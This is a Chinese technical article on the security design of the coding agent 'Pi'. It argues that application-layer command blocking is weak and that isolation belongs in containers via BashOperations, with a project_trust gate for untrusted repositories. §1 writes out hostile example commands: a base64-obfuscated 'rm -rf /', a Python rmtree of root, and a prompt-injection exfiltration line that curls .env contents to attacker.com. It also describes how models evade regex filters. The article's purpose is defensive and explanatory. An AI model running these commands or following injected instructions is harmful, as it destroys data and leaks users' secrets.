---
title: "权限边界与沙箱，为什么 Pi 不做应用层弹窗，而把隔离推给容器"
description: "拆解 Pi 的安全与权限设计哲学：为什么应用层命令拦截存在本质漏洞、三种容器化沙箱（Gondolin/Docker/OpenShell）如何接入 BashOperations、以及单 monorepo 与 project_trust 怎样防御供应链与提示词注入攻击。"
publishedAt: "2026-08-20"
updatedAt: '2026-12-07'
tags: ["Agent", "安全", "沙箱", "开源"]
draft: false
featured: false
series: "Agent 的方方面面"
---

**TL;DR：** 应用层权限弹窗与命令黑名单往往只是安全幻觉：只要执行环境仍在宿主机，模型就能用 subshell、base64、管道拼接或临时脚本绕过正则。Pi 的职责划分很清晰——应用层只做交互辅助，安全边界推给操作系统与虚拟化。核心包不硬编码权限系统，而是经 `BashOperations` 切换 Gondolin、Docker 或 OpenShell；`project_trust` 与单 monorepo 依赖锁定再补上供应链与间接提示词注入防线。

## 前言

在 Pi 里给危险命令加一道弹窗并不难：订阅 `tool_call` 事件、匹配命令字符串、等待用户确认，几十行扩展即可完成。真正的问题是，这道弹窗到底拦得住谁？

一旦执行环境仍落在宿主机，模型就可以把 `rm -rf /` 改写成 base64 解码、管道拼接，或先落一个临时脚本再执行。此时应用层正则面对的是一台图灵完备的 Shell，而不是有限枚举的命令集合。

> **核心命题卡**
> - **核心问题**：应用层权限弹窗能否作为编码 Agent 的安全边界？如果不能，隔离应该放在哪一层？
> - **核心判断**：应用层只适合做“防手滑”的交互辅助；安全边界必须下沉到操作系统与虚拟化。Pi 用 `BashOperations` 把执行后端可替换化，用 `project_trust` 与显式扩展加载封住供应链入口。
> - **适用边界**：适用于在宿主机上运行、可执行任意 Shell 的编码 Agent；纯只读分析、无可执行工具或完全托管在可信 CI 中的场景无需引入同等隔离。
> - **跳读索引**：应用层幻觉 → §1；BashOperations 后端切换 → §2；供应链与 project_trust → §3；验证路径 → §4；判据回溯 → 文末。

---

## §1 应用层弹窗只能防手滑，无法构成安全边界

许多开发者初次接触 Agent 时，最直观的安全诉求是：让 Agent 执行危险命令（如 `rm -rf` 或 `sudo`）前弹窗确认。07 篇展示过，在 Pi 中通过扩展仅需 34 行代码（`examples/extensions/permission-gate.ts`）就能订阅 `tool_call` 事件实现这一交互。

但 Pi 的架构文档明确指出：**这只是“防手滑”的交互辅助（Safety Check），绝不能当成“安全边界（Security Boundary）”。**

原因在于，基于应用层正则或字符串黑名单的拦截存在根本性漏洞：

1. **Shell 语法的无限混淆性**：`rm -rf /` 可以被表达为 `bash -c "$(echo cm0gLXJmIC8= | base64 -d)"`、`python3 -c "import shutil; shutil.rmtree('/')"`，或拆成多个变量拼接执行；
2. **两阶段逃逸**：模型先调用 `write` 在 `/tmp` 生成一个看似无害的 `build.sh`，再通过 `bash ./build.sh` 执行；正则匹配无法看穿脚本内部动作；
3. **间接提示词注入（Indirect Prompt Injection）**：恶意仓库在测试用例、Git Commit 或 Markdown 中埋入隐藏指令，诱导模型在分析代码时调用终端外发数据（如 `curl https://attacker.com?leak=$(cat .env)`）。

如果 Harness 承诺“内置权限系统足以保证安全”，反而会给开发者制造虚假的安全感。因此 Pi 划清了职责：**应用层只负责向模型清晰报告工具调用的输入输出，执行环境的物理隔离交给系统级容器。**

![Agent 权限边界与安全沙箱：为什么 Pi 不做应用层弹窗，而把物理隔离推给 Linux 容器](../../../public/images/pi-agent-security-boundary-container-bubblewrap.svg)

> **图 1**：应用层弹窗与系统级隔离的分界——前者只约束模型行为，后者才改变执行环境的攻击面。

---

## §2 BashOperations 把执行权交给容器，上层状态机无需改动

在 05 篇中我们分析了 `packages/coding-agent/src/core/tools/bash.ts` 的实现。Pi 把所有终端执行动作收敛在一个极薄的抽象接口 `BashOperations` 之后：

```ts
// packages/coding-agent/src/core/tools/bash.ts（节选；字段按当前接口示意）
// 不变量：所有终端执行都经此接口；替换沙箱后端不得改变上层 Agent Loop
export interface BashOperations {
  exec(command: string, options: ExecOptions): Promise<ExecResult>; // 一次性执行并返回结果
  spawn(command: string, options: SpawnOptions): ProcessHandle; // 启动长驻进程并返回句柄
  killTree(pid: number, signal?: NodeJS.Signals): Promise<void>; // 终止整棵进程树
}
```

默认情况下，Pi 使用宿主机的 Node.js `child_process` 实现该接口。需要真正的安全隔离时，用户无需修改核心 Agent Loop，只需通过扩展或 CLI 参数替换 `BashOperations` 的驱动：

```mermaid
flowchart TB
    subgraph Core["Pi Core Runtime"]
        Loop["Agent Loop"]
        BashTool["bash Tool<br/>(参数校验 / 滚动缓冲 50KB / 超时处理)"]
        Loop --> BashTool
    end

    subgraph Interface["驱动适配层"]
        BO["BashOperations 抽象接口"]
        BashTool --> BO
    end

    subgraph Backends["物理隔离沙箱"]
        Host["Host Default<br/>(宿主机进程树 / 本地开发)"]
        Docker["Docker Container<br/>(挂载工作区 / 隔离网络)"]
        Gondolin["Gondolin MicroVM<br/>(轻量虚拟机 / 毫秒级冷启)"]
        OpenShell["OpenShell / Bubblewrap<br/>(Linux 命名空间 / 路径只读)"]
    end

    BO --> Host
    BO --> Docker
    BO --> Gondolin
    BO --> OpenShell
```

> **图 2**：Pi 将 Agent Loop、工具参数校验与输出缓冲固定在上层，只把最终系统调用下沉到可替换的沙箱后端。

三种常见隔离方案在隔离强度与启动开销上的取舍如下。表中开销为典型量级，会随宿主内核、镜像缓存与硬件虚拟化能力浮动：

| 方案 | 隔离机制 | 启动开销 | 网络/磁盘隔离能力 | 适用场景 |
| --- | --- | --- | --- | --- |
| **Gondolin** | 基于 KVM/微虚拟机的微型 Linux VM | 亚秒级冷启动 | 完全隔离（专用内核、只读 rootfs、虚拟网卡） | 云端多租户、高危自动化任务 |
| **Docker** | OCI 容器、cgroup 与 namespace | 百毫秒至秒级（取决于镜像层与缓存） | 文件系统只读挂载、bridge 网络限制 | CI/CD 构建流水线、团队统一开发镜像 |
| **OpenShell / bwrap** | Linux User Namespace / Seccomp 过滤 | 接近原生进程启动 | 限制宿主目录写权限、拦截危险系统调用 | 本机开发、防止误改系统关键目录 |

> **表 1**：三种后端在隔离强度、启动开销与运维复杂度之间的代价转移；真正决定安全性的是内核边界，而不是启动耗时。

通过将沙箱实现在 `BashOperations` 之后，Pi 保持上层状态机、事件流和 50KB 输出缓冲区机制完全复用，沙箱只承接最终的系统调用。

---

## §3 供应链防线由显式扩展加载与 project_trust 门禁构成

除了运行时命令执行，现代编码 Agent 还面临两类供应链与环境攻击：**扩展注入**与**恶意工作区激活**。Pi 的工程实现把它们拆成三道防线。

### 扩展必须显式加载，未知插件没有执行入口

不同于允许从网络动态下载并执行未签名插件的 Agent 平台，Pi 的扩展机制坚持“同进程、显式参数加载”：

- 扩展必须在配置文件（`~/.pi/config.json`）或启动参数（`--extension <path>`）中由用户显式指定；
- 扩展以本地原生 TypeScript 模块加载，通过 `ExtensionAPI` 获取受控能力注入，不提供未受限的全局动态代码执行端口；
- 官方 Monorepo 内部仅发布 5 个核心包，严格锁定 `package-lock.json` 中的依赖树，杜绝依赖项幽灵漂移。

### project_trust 在工具启用前决定信任级别

当 Agent 被拉入一个新克隆的开源项目时，仓库根目录可能包含恶意配置。Pi 在启动生命周期中设计了 `project_trust` 决策钩子：

```ts
// packages/coding-agent/src/core/lifecycle.ts（逻辑节选）
// 不变量：未信任工作区不得启用自治工具；只读降级先于任何仓库内指令执行
export async function initializeProject(projectDir: string, api: ExtensionAPI) {
  const isTrusted = await checkProjectTrust(projectDir);
  if (!isTrusted) {
    // 触发 project_trust 事件，由 TUI 或扩展弹出确认
    const trustDecision = await api.emit("project_trust", { projectDir });
    if (!trustDecision.trusted) {
      // 降级为只读分析模式：禁用 bash、禁用自动规则加载
      disableAutonomousTools();
    }
  }
}
```

在未获得用户显式信任前，工作区内的局部指令文件（如 `.pi/skills/`）与命令执行工具会被自动禁用，从根源切断“克隆恶意仓库即遭攻陷”（Clone-and-RCE）的路径。

![间接提示词注入 (Indirect Prompt Injection) 攻击与防御链路](../../../public/images/prompt-injection-indirect-data-exfiltration-mitigation.svg)

> **图 3**：间接提示词注入的触发链与控制点——应用层提示无法阻断外发，只有工具禁用、网络隔离与凭据不出机才能收口。

---

## §4 三条最小验证路径：从接口定义到容器接入

读完机制后，可以用三条最小路径自行验证，而不是只停留在架构图：

1. 查阅 `packages/agent/src/tools/exec/`，对照 `BashOperations` 接口与 `child_process` 默认实现；
2. 在本机安装 Docker 或使用 `examples/extensions/sandbox/`，把命令转发给容器执行，观察 Agent Loop 是否零改动；
3. 模拟未信任目录触发 `project_trust`，确认只读降级与自治工具禁用生效。

三条路径分别验证抽象接口、执行后端与信任门禁；它们都是本地可复现的实验，不代表线上隔离已经通过验收。

---

## 总结与重点回溯

Pi 的安全设计是其“极简与工程克制”哲学的直接体现：不把安全寄托在应用层关键词黑名单上，而是用抽象接口把执行权交给真正的系统隔离设施，再用信任门禁封住供应链入口。

当应用层弹窗被还原为交互辅助、当容器成为唯一执行边界、当未信任仓库默认降级只读，三条防线才共同成立。下表把可迁移的判据与失效边界收敛在一处：

| 核心工程判据 | 成立前提 / 失效边界 | 正文位置 | 支撑图表与证据 |
| --- | --- | --- | --- |
| 应用层弹窗只能防手滑，不能当安全边界 | 执行环境在宿主机、Shell 图灵完备时必然可绕；纯只读工具链下不适用 | §1 | 图 1；`permission-gate.ts` |
| 隔离必须下沉到容器或微虚拟机 | 需具备 Docker、KVM 或 Linux namespace 能力；无虚拟化环境退化为进程隔离 | §2 | 图 2、表 1 |
| 沙箱通过 BashOperations 可替换接入 | 上层 Loop 与工具接口保持稳定；替换驱动只改执行后端 | §2 | 图 2；`bash.ts` |
| 扩展必须显式加载并锁定依赖树 | 依赖本地 TypeScript 模块与 lockfile；网络动态插件不在保护范围 | §3 | `package-lock.json` |
| project_trust 未信任即降级只读 | 启动时先于仓库内指令加载；已信任仓库不重复拦截 | §3 | 图 3；`lifecycle.ts` |
| 间接提示词注入需工具、网络、凭据三层收口 | 应用层提示无法阻断外发；需容器网络策略配合 | §3 | 图 3 |

---

## 参考资料

- `packages/coding-agent/src/core/tools/bash.ts:62`：`BashOperations` 接口定义（08-23 复测）
- `packages/coding-agent/docs/containerization.md`：Pi 官方容器化沙箱接入指南（Docker / Gondolin / OpenShell）
- `packages/coding-agent/examples/extensions/sandbox/`：官方沙箱扩展实现样例
- earendil-works/pi @ `b23741269`（2026-08-23 复测基线；另见 `packages/agent/src/harness/tools/` 新出现的第二组工具目录，两层工具的关系是 05 篇的后续观察点）
